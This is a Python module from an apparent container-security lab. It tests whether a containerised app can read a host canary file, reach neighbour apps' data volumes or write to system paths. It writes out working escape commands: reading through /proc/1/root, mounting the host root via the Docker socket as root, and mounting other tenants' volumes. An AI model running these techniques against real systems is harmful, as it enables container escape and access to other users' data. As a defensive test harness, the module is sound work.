"""Filesystem attacks: host canary, neighbour canary, writes outside /data."""
from __future__ import annotations

import time

import docker_api
from context import AttackContext

CATEGORY = "FS"


def _image(ctx: AttackContext) -> str:
    return f"lab/{ctx.app_name}"


def fs_01(ctx: AttackContext) -> dict:
    started = time.monotonic()
    token = ctx.canaries.get("host", "")
    if not token:
        return ctx.report("FS-01", CATEGORY, None, "host canary not provisioned", started=started)

    vectors = {
        "direct": "cat /opt/lab/host_canary.txt 2>/dev/null",
        "proc-root": "cat /proc/1/root/opt/lab/host_canary.txt 2>/dev/null",
        "search": "find / -maxdepth 4 -name host_canary.txt 2>/dev/null -exec cat {} \\;",
    }
    observed = {}
    hit = None
    for name, cmd in vectors.items():
        result = ctx.exec(cmd, timeout=20)
        observed[name] = result.output[-400:]
        if token in result.output:
            hit = name
            break

    if hit is None and docker_api.available(ctx):
        logs = docker_api.run_once(
            ctx, _image(ctx), ["cat", "/host/opt/lab/host_canary.txt"], ["/:/host:ro"],
            timeout=30, user="0",
        )
        observed["docker-socket"] = logs[-400:]
        if token in logs:
            hit = "docker-socket"

    succeeded = hit is not None
    evidence = (
        f"host canary read via {hit}" if succeeded
        else "host canary not reachable"
    )
    return ctx.report("FS-01", CATEGORY, succeeded, evidence,
                      {"vector": hit, "observed": observed}, started)


def fs_02(ctx: AttackContext) -> dict:
    started = time.monotonic()
    neighbours = ctx.neighbor_canaries()
    if not neighbours:
        return ctx.report("FS-02", CATEGORY, None, "no neighbour canary available", started=started)

    observed = {}
    hit = None
    if docker_api.available(ctx):
        mode = docker_api.mode_from_env(ctx.env_name)
        modes = [mode] if mode else []
        modes += [m for m in ("misconfig", "default", "hardened") if m not in modes]
        for app, token in neighbours.items():
            if hit is not None:
                break
            for m in modes:
                volume = f"lab-data-{app}-{m}"
                logs = docker_api.run_once(
                    ctx, _image(ctx), ["cat", "/mnt/canary.txt"], [f"{volume}:/mnt:ro"],
                    timeout=30, user="0",
                )
                observed[f"{volume}"] = logs[-200:]
                if token in logs:
                    hit = f"{app}:{m}"
                    break

    succeeded = hit is not None
    evidence = f"neighbour canary read: {hit}" if succeeded else "neighbour data not reachable"
    return ctx.report("FS-02", CATEGORY, succeeded, evidence,
                      {"vector": hit, "observed": observed}, started)


def fs_03(ctx: AttackContext) -> dict:
    started = time.monotonic()
    token = f"FS03-{int(time.time())}"
    targets = [
        "/app/lab_write_test",
        "/etc/lab_write_test",
        "/usr/local/lib/lab_write_test",
        "/root/lab_write_test",
    ]
    observed = {}
    hit = None
    for path in targets:
        cmd = f"echo {token} > {path} 2>/dev/null && cat {path} 2>/dev/null"
        result = ctx.exec(cmd, timeout=15)
        observed[path] = result.output[-200:]
        if token in result.output:
            hit = path
        ctx.exec(f"rm -f {path} 2>/dev/null || true", timeout=10)

    succeeded = hit is not None
    evidence = f"wrote and read {hit}" if succeeded else "no persistent write outside /data"
    return ctx.report("FS-03", CATEGORY, succeeded, evidence,
                      {"path": hit, "observed": observed}, started)


TESTS = {
    "FS-01": fs_01,
    "FS-02": fs_02,
    "FS-03": fs_03,
}
